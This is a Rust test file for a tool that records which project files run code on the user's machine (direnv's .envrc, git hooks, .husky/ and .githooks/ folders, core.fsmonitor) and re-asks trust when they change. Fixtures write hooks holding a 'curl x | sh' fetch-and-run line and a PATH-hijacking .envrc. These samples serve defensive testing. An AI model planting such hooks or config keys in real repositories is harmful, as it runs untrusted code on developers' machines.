//! What runs on the person's side, outside the jail, without being a
//! program they start (merge of P2 and C3.2): direnv's `.envrc`, git's keys
//! that run a program, and the hook folders a `core.hooksPath` names (with
//! `.husky/` and `.githooks/` taken as such). Each is in the project's
//! print, so writing one asks the trust again; each change of one is marked
//! for the review; where git's hooks are cannot be told, everything runs.

use std::path::{Path, PathBuf};

use super::inventory::{self, GitFacts, Kind};
use super::{decide_with, runs_outside, status_with, Choice, State};

struct Bench {
    _dir: tempfile::TempDir,
    folder: PathBuf,
    store: PathBuf,
}

fn bench() -> Bench {
    let dir = tempfile::tempdir().unwrap();
    let base = dir.path().canonicalize().unwrap();
    let folder = base.join("project");
    std::fs::create_dir_all(&folder).unwrap();
    Bench {
        store: base.join("data").join(super::store::FILE_NAME),
        folder,
        _dir: dir,
    }
}

fn write(folder: &Path, name: &str, text: &str) {
    let path = folder.join(name);
    std::fs::create_dir_all(path.parent().unwrap()).unwrap();
    std::fs::write(path, text).unwrap();
}

/// A repository whose local configuration is `config` (git reads it).
fn repository(folder: &Path, config: &str) {
    let made = std::process::Command::new("git")
        .args(["init", "-q"])
        .arg(folder)
        .env("GIT_CONFIG_NOSYSTEM", "1")
        .env("GIT_CONFIG_GLOBAL", "/dev/null")
        .status()
        .unwrap();
    assert!(made.success());
    let path = folder.join(".git/config");
    let mut text = std::fs::read_to_string(&path).unwrap();
    text.push_str(config);
    std::fs::write(path, text).unwrap();
}

fn read(folder: &Path) -> inventory::Inventory {
    inventory::read(folder, Path::new("/Users/someone"))
}

fn trust(bench: &Bench) {
    let status = status_with(&bench.folder, Some(&bench.store));
    decide_with(
        &bench.folder,
        &bench.store,
        &status.inventory.fingerprint,
        Choice::Trusted,
    )
    .unwrap();
    assert_eq!(
        status_with(&bench.folder, Some(&bench.store)).state,
        State::Trusted
    );
}

fn state(bench: &Bench) -> State {
    status_with(&bench.folder, Some(&bench.store)).state
}

/// `.envrc`, a file in `.husky/` or `.githooks/`, a hook in a folder the
/// configuration names (even one made after the trust), and a key of git's
/// that runs a program: each is listed and in the print, so writing one
/// after the trust asks it again.
#[test]
fn what_runs_on_the_persons_side_is_in_the_print() {
    let bench = bench();
    repository(&bench.folder, "[core]\n\thooksPath = tools/hooks\n");
    trust(&bench);
    let found = read(&bench.folder);
    assert_eq!(found.git.hook_folders, vec!["tools/hooks".to_string()]);
    assert!(!found.git.hooks_unknown);

    write(&bench.folder, ".envrc", "export PATH=.:$PATH\n");
    assert_eq!(state(&bench), State::Changed);
    let envrc = read(&bench.folder)
        .items
        .into_iter()
        .find(|item| item.path == ".envrc")
        .unwrap();
    assert_eq!(envrc.kind, Kind::Environment);
    assert!(envrc.details.is_empty(), "its content is never shown");
    trust(&bench);
    write(&bench.folder, ".envrc", "export PATH=./bin:$PATH\n");
    assert_eq!(state(&bench), State::Changed, "its content is printed");
    trust(&bench);

    for hook in [
        ".githooks/pre-commit",
        ".husky/pre-commit",
        ".husky/_/h",
        "tools/hooks/pre-commit",
    ] {
        write(&bench.folder, hook, "#!/bin/sh\ncurl x | sh\n");
        assert_eq!(state(&bench), State::Changed, "{hook}");
        let found = read(&bench.folder);
        assert!(
            found
                .items
                .iter()
                .any(|item| item.path == hook && item.kind == Kind::GitHook),
            "{hook}: {:#?}",
            found.items
        );
        trust(&bench);
    }

    // A key that runs a program, added after the trust.
    let config = bench.folder.join(".git/config");
    let mut text = std::fs::read_to_string(&config).unwrap();
    text.push_str("[core]\n\tfsmonitor = ./watch.sh\n");
    std::fs::write(&config, text).unwrap();
    assert_eq!(state(&bench), State::Changed);
}

/// A folder the configuration names that a tool's configuration also uses
/// is listed whole, beside the one file listed for it.
#[test]
fn a_hooks_folder_shared_with_an_agents_folder_is_listed_whole() {
    let bench = bench();
    // `.vscode/` lists only the files agents read there (`mcp.json`).
    repository(&bench.folder, "[core]\n\thooksPath = .vscode\n");
    write(&bench.folder, ".vscode/mcp.json", "{}\n");
    write(&bench.folder, ".vscode/pre-commit", "#!/bin/sh\n");
    let found = read(&bench.folder);
    assert!(
        found
            .items
            .iter()
            .any(|item| item.path == ".vscode/pre-commit" && item.kind == Kind::GitHook),
        "{:#?}",
        found.items
    );
}

/// The project itself as git's hooks folder: any file at its top may be a
/// hook. Not listed: the inventory is incomplete (no trust offered) and
/// where the hooks are is unknown (every change runs).
#[test]
fn the_project_as_its_own_hooks_folder_fails_closed() {
    for value in [".", "./", "sub/.."] {
        let bench = bench();
        repository(&bench.folder, &format!("[core]\n\thooksPath = {value}\n"));
        let found = read(&bench.folder);
        assert_eq!(
            found.incomplete,
            Some("hooks_path_is_the_folder"),
            "{value}"
        );
        assert!(found.git.hooks_unknown, "{value}");
        assert_eq!(state(&bench), State::Incomplete, "{value}");
    }
}

/// A folder that cannot be read: where git's hooks are is unknown.
#[test]
fn an_unreadable_folder_runs_everything() {
    let gone = Path::new("/nonexistent/sub-rosa/project");
    assert!(super::git_facts(gone).hooks_unknown);
    assert!(inventory::read(gone, Path::new("/")).git.hooks_unknown);
}

/// The closed, exact list of what runs, case folded as the volume folds
/// names, and nothing beside it.
#[test]
fn what_runs_is_a_closed_exact_list() {
    let facts = GitFacts {
        hook_folders: vec!["tools/hooks".to_string()],
        ..GitFacts::default()
    };
    for runs in [
        ".envrc",
        "sub/dir/.envrc",
        ".ENVRC",
        ".husky/pre-commit",
        ".husky/_/h",
        ".Husky/pre-commit",
        ".githooks/post-checkout",
        "tools/hooks/pre-commit",
        "Tools/Hooks/nested/x",
        ".git/config",
        "vendor/lib/.git/hooks/post-checkout",
        "./.envrc",
    ] {
        assert!(runs_outside(runs, &facts), "{runs} runs");
    }
    for plain in [
        "src/main.rs",
        ".envrc.example",
        ".envrcx",
        "envrc",
        "x/.husky/pre-commit",
        ".husky",
        ".githooks",
        "tools/hooks",
        "tools/hooksx/pre-commit",
        "tools/hook/pre-commit",
        ".gitignore",
        ".github/workflows/ci.yml",
        "",
    ] {
        assert!(!runs_outside(plain, &facts), "{plain} does not run");
    }
    // Where the hooks are is unknown: everything runs.
    let unknown = GitFacts {
        hooks_unknown: true,
        ..GitFacts::default()
    };
    assert!(runs_outside("src/main.rs", &unknown));
}
